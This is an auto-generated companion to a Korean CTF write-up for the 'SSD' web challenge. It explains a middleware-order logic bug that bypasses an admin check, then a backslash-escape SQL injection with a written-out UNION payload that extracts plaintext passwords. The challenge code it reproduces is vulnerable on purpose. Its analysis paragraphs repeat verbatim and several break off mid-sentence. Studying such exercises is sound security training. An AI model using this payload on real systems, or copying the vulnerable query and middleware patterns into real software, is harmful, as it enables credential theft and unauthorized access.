# SSD

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3A2D5BCC20FA7D2B`
> Repository: layer7-kr/SSD-CTF-2025-Challenges
> Original path: WEB/SSD/exploit/README.md
> Source: https://github.com/layer7-kr/SSD-CTF-2025-Challenges/blob/3efa3324bccffbbee1931429cf17e8f29063f47c/WEB/SSD/exploit/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** SSD CTF 2025 Challenges
**Difficulty:** 

## Description

Logic Bug SQL Injection (Insufficient SQL Mitigation)

## Concept

Logic Bug SQL Injection (Insufficient SQL Mitigation)

## Objective

Reproduce the documented solution for SSD and recover the flag.

## Prerequisites

- SQL injection UNION attacks

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Analysis (command 2)
- Analysis (command 3)
- 1. Logic Bug

## Phases

### analysis: Analysis

CTF Player의 시선에서 Write-Up을 써보도록 하겠습니다. mysql/init.sql 파일을 확인하면 플래그가 admin 계정의 데이터로 저장되어 있음을 발견할 수 있습니다. admin의 data에 flag를 추가합니다. 수상한 점은 plain_password를 저장한다는 점입니다. src/index.js를 살펴보면 authAPI, adminAPI, ssdAPI가 주요 기능임을 알 수 있습니다. (출제자 노트 : 프론트엔드 제작이 귀찮았습니다 - 허허) authAPI에는 간단한 register/login 기능이 존재하고 별다른 취약점은 존재하지 않아 보입니다. Login후 JWT Sign된 token을 주는데 src/middlewares/authMiddleware.js를 보면 Bearer Token 형식으로 요청을 보내야 합니다. adminAPI에는 users를 나열할 수 있는 기능이 존재하고, /dev라는 수상한 엔드포인트가 있습니다. sqlGuard라는 보안 로직을 적

Documented artifact:
-- 데이터베이스 선택
USE ssd_database;

-- 권한 설정
GRANT ALL PRIVILEGES ON ssd_database.* TO 'ssd_user'@'%';
FLUSH PRIVILEGES;

-- users 테이블
CREATE TABLE IF NOT EXISTS users (
    id INT AUTO_INCREMENT PRIMARY KEY,
    username VARCHAR(50) NOT NULL UNIQUE,
    email VARCHAR(100) NOT NULL UNIQUE,
    password VARCHAR(255) NOT NULL,
    plain_password VARCHAR(255),
    role ENUM('user','admin') DEFAULT 'user',
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
);

-- datas 테이블
CREATE TABLE IF NOT EXISTS datas (
    id INT AUTO_INCREMENT PRIMARY KEY,
    user_id INT NOT NULL,
    data_key VARCHAR(100) NOT NULL,
    data_value TEXT,
    created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE
);

INSERT INTO users (username, email, plain_password, password, role) VALUES ('admin', 'admin@gmail.com', 'REDACTED' ,'$2b$10$DorSD/NoHqxl99kbvZsb1OEeaEs3XRgkSa.NvBEFNWTll.ouO1Qjq', 'admin');
INSERT INTO datas (user_id, data_key, d

### analysis: Analysis (command 2)

CTF Player의 시선에서 Write-Up을 써보도록 하겠습니다. mysql/init.sql 파일을 확인하면 플래그가 admin 계정의 데이터로 저장되어 있음을 발견할 수 있습니다. admin의 data에 flag를 추가합니다. 수상한 점은 plain_password를 저장한다는 점입니다. src/index.js를 살펴보면 authAPI, adminAPI, ssdAPI가 주요 기능임을 알 수 있습니다. (출제자 노트 : 프론트엔드 제작이 귀찮았습니다 - 허허) authAPI에는 간단한 register/login 기능이 존재하고 별다른 취약점은 존재하지 않아 보입니다. Login후 JWT Sign된 token을 주는데 src/middlewares/authMiddleware.js를 보면 Bearer Token 형식으로 요청을 보내야 합니다. adminAPI에는 users를 나열할 수 있는 기능이 존재하고, /dev라는 수상한 엔드포인트가 있습니다. sqlGuard라는 보안 로직을 적

```js
const express = require('express');
const path = require('path');
const cookieParser = require('cookie-parser');
const app = express();

let EXTERNAL_PORT = 3000;

const authAPI = require(path.join(__dirname, 'apis', 'auth.js'));
const adminAPI = require(path.join(__dirname, 'apis', 'admin.js'));
const ssdAPI = require(path.join(__dirname, 'apis', 'ssd.js'));

app.use(express.json());
app.use(cookieParser());

app.use('/api/auth', authAPI);
app.use('/api/admin', adminAPI);
app.use('/api/ssd', ssdAPI);

...

app.listen(
    EXTERNAL_PORT,
    () => {
        console.log('Server started');
    }
)
```

### analysis: Analysis (command 3)

CTF Player의 시선에서 Write-Up을 써보도록 하겠습니다. mysql/init.sql 파일을 확인하면 플래그가 admin 계정의 데이터로 저장되어 있음을 발견할 수 있습니다. admin의 data에 flag를 추가합니다. 수상한 점은 plain_password를 저장한다는 점입니다. src/index.js를 살펴보면 authAPI, adminAPI, ssdAPI가 주요 기능임을 알 수 있습니다. (출제자 노트 : 프론트엔드 제작이 귀찮았습니다 - 허허) authAPI에는 간단한 register/login 기능이 존재하고 별다른 취약점은 존재하지 않아 보입니다. Login후 JWT Sign된 token을 주는데 src/middlewares/authMiddleware.js를 보면 Bearer Token 형식으로 요청을 보내야 합니다. adminAPI에는 users를 나열할 수 있는 기능이 존재하고, /dev라는 수상한 엔드포인트가 있습니다. sqlGuard라는 보안 로직을 적

```js
function authMiddleware(req, res, next) {
  const authHeader = req.headers["authorization"];

  const token = <REDACTED_SECRET> && authHeader.split(" ")[1];

  if (!token) {
    return res.status(401).json({ message: "토큰이 필요합니다." });
  }

  jwt.verify(token, SECRET_KEY, (err, user) => {
    if (err)
      return res.status(403).json({ message: "유효하지 않은 토큰입니다." });

    req.user = user;
    next();
  });
}
```

### analysis: 1. Logic Bug

src/apis/admin.js를 자세히 살펴보면 취약점이 존재합니다. middleware를 로드할 때 adminMiddleware -> authMiddleware 순서대로 로드하고 있습니다. adminMiddleware는 req.user && req.user.role !== "admin", 즉 로그인이 되었고, role이 admin이 아닐 때 403을 반환합니다. 하지만 authMiddleware를 거치지 않아 req.user는 undefined가 되고 이를 우회할 수 있습니다. (IDOR 취약점이라 부르기도 합니다.) 이는 개발자가 저지를 수 있는 구현 상의 실수 중 하나입니다. 보안적 관점에서 이러한 일들을 예방하기 위해서는 Code Testing이 중요합니다. 또한 코드 분석을 통하지 않고도 우연히 요청을 보내다가 실행되는 것을 보고 취약점을 발견하셨을 수도 있을 것 같습니다.

```js
router.post("/dev", adminMiddleware, authMiddleware, typeGuard({
    username: String,
    email: String
}), sqlGuard([
    'username', 'email'
]), async (req, res) => {
    ...
});
```

### analysis: 1. Logic Bug (command 2)

src/apis/admin.js를 자세히 살펴보면 취약점이 존재합니다. middleware를 로드할 때 adminMiddleware -> authMiddleware 순서대로 로드하고 있습니다. adminMiddleware는 req.user && req.user.role !== "admin", 즉 로그인이 되었고, role이 admin이 아닐 때 403을 반환합니다. 하지만 authMiddleware를 거치지 않아 req.user는 undefined가 되고 이를 우회할 수 있습니다. (IDOR 취약점이라 부르기도 합니다.) 이는 개발자가 저지를 수 있는 구현 상의 실수 중 하나입니다. 보안적 관점에서 이러한 일들을 예방하기 위해서는 Code Testing이 중요합니다. 또한 코드 분석을 통하지 않고도 우연히 요청을 보내다가 실행되는 것을 보고 취약점을 발견하셨을 수도 있을 것 같습니다.

```js
function adminMiddleware(req, res, next) {
  if (req.user && req.user.role !== "admin") {
    return res.sendStatus(403);
  }
  return next();
}

module.exports = { adminMiddleware };
```

### exploitation: 2. SQL Injection

admin 검증을 우회하였으므로 이제 admin의 기능을 사용할 수 있습니다. typeGuard는 req.body를 검증하는 역할을 합니다. sqlGuard를 보면 간단하게 SQL Injection을 방어하고 있는 것을 알 수 있습니다. 애플리케이션은 ', -, /, \*, = 문자가 포함되어 있는지 검사하고, 발견되면 400을 반환합니다. 하지만 \ 문자는 차단하지 않았기 때문에 이를 악용할 수 있습니다. 예를 들어, 다음과 같은 쿼리를 보낼 수 있습니다: 여기서 \ 문자는 따옴표를 escape하여 username='\' AND email=까지를 하나의 문자열로 처리하게 만듭니다. 이후 이어지는 EMAIL 부분에서 문자열 구문을 벗어나면서 email 값에 원하는 SQL을 주입할 수 있게 됩니다. plain_password를 구하기 위해서 Union을 사용하여 구할 수 있습니다. 이후 admin으로 로그인하여 FLAG를 읽어오면 됩니다.

```js
// TODO
router.post(
  "/dev",
  adminMiddleware,
  authMiddleware,
  typeGuard({
    username: String,
    email: String,
  }),
  sqlGuard(["username", "email"]),
  async (req, res) => {
    const { username, email } = req.body;

    try {
      const [rows] = await pool.query(
        `SELECT id, username, email, role, created_at FROM users WHERE username='${username}' AND email='${email}'`
      );
      res.json(rows);
    } catch (err) {
      console.error(err);
      res.status(500).json({ message: "서버 오류" });
    }
  }
);
```

**Expected:** username : \
email : and 0 union select id, username, plain_password, role, created_at from users where username like \"admin\";#

### exploitation: 2. SQL Injection (command 2)

admin 검증을 우회하였으므로 이제 admin의 기능을 사용할 수 있습니다. typeGuard는 req.body를 검증하는 역할을 합니다. sqlGuard를 보면 간단하게 SQL Injection을 방어하고 있는 것을 알 수 있습니다. 애플리케이션은 ', -, /, \*, = 문자가 포함되어 있는지 검사하고, 발견되면 400을 반환합니다. 하지만 \ 문자는 차단하지 않았기 때문에 이를 악용할 수 있습니다. 예를 들어, 다음과 같은 쿼리를 보낼 수 있습니다: 여기서 \ 문자는 따옴표를 escape하여 username='\' AND email=까지를 하나의 문자열로 처리하게 만듭니다. 이후 이어지는 EMAIL 부분에서 문자열 구문을 벗어나면서 email 값에 원하는 SQL을 주입할 수 있게 됩니다. plain_password를 구하기 위해서 Union을 사용하여 구할 수 있습니다. 이후 admin으로 로그인하여 FLAG를 읽어오면 됩니다.

```js
const express = require("express");

const router = express.Router();

/**
 *
 * @param {Object} config - {"Name": "Type"}
 * @returns
 */
const typeGuard = (config) => {
  /**
   *
   * @param {express.Request} req
   * @param {express.Response} res
   * @param {express.NextFunction} next
   */
  return (req, res, next) => {
    if (
      !config ||
      typeof config !== "object" ||
      (req.method != "POST" && req.method != "PUT")
    )
      return next();

    let body = Object.create(null);

    for (const name in config) {
      const type = config[name];
      const value = name in req.body && req.body[name];

      if (
        typeof value !== typeof type() ||
        value === undefined ||
        value === null
      )
        return res.sendStatus(400);
      body[name] = value;
    }

    req.body = body;
    return next();
  };
};
```

**Expected:** username : \
email : and 0 union select id, username, plain_password, role, created_at from users where username like \"admin\";#

### exploitation: 2. SQL Injection (command 3)

admin 검증을 우회하였으므로 이제 admin의 기능을 사용할 수 있습니다. typeGuard는 req.body를 검증하는 역할을 합니다. sqlGuard를 보면 간단하게 SQL Injection을 방어하고 있는 것을 알 수 있습니다. 애플리케이션은 ', -, /, \*, = 문자가 포함되어 있는지 검사하고, 발견되면 400을 반환합니다. 하지만 \ 문자는 차단하지 않았기 때문에 이를 악용할 수 있습니다. 예를 들어, 다음과 같은 쿼리를 보낼 수 있습니다: 여기서 \ 문자는 따옴표를 escape하여 username='\' AND email=까지를 하나의 문자열로 처리하게 만듭니다. 이후 이어지는 EMAIL 부분에서 문자열 구문을 벗어나면서 email 값에 원하는 SQL을 주입할 수 있게 됩니다. plain_password를 구하기 위해서 Union을 사용하여 구할 수 있습니다. 이후 admin으로 로그인하여 FLAG를 읽어오면 됩니다.

```js
/**
 *
 * @param {Array} params
 * @param {String} mode
 * @returns
 */
const sqlGuard = (params, mode = "strict") => {
  STRICT = ["'", "-", "/", "*", "="];

  /**
   *
   * @param {express.Request} req
   * @param {express.Response} res
   * @param {express.NextFunction} next
   */
  if (mode == "strict")
    return (req, res, next) => {
      for (name of params) {
        const value = req.body[name];
        if (typeof value != "string") return res.sendStatus(400);

        if (STRICT.some((v, i) => value.includes(v)))
          return res.sendStatus(400);
      }
      return next();
    };
  else
    return (req, res, next) => {
      return next();
    };
};
```

**Expected:** username : \
email : and 0 union select id, username, plain_password, role, created_at from users where username like \"admin\";#

## Source

- Repository: `layer7-kr/SSD-CTF-2025-Challenges`
- Path: `WEB/SSD/exploit/README.md`
- Commit: `3efa3324bccffbbee1931429cf17e8f29063f47c`
- URL: https://github.com/layer7-kr/SSD-CTF-2025-Challenges/blob/3efa3324bccffbbee1931429cf17e8f29063f47c/WEB/SSD/exploit/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
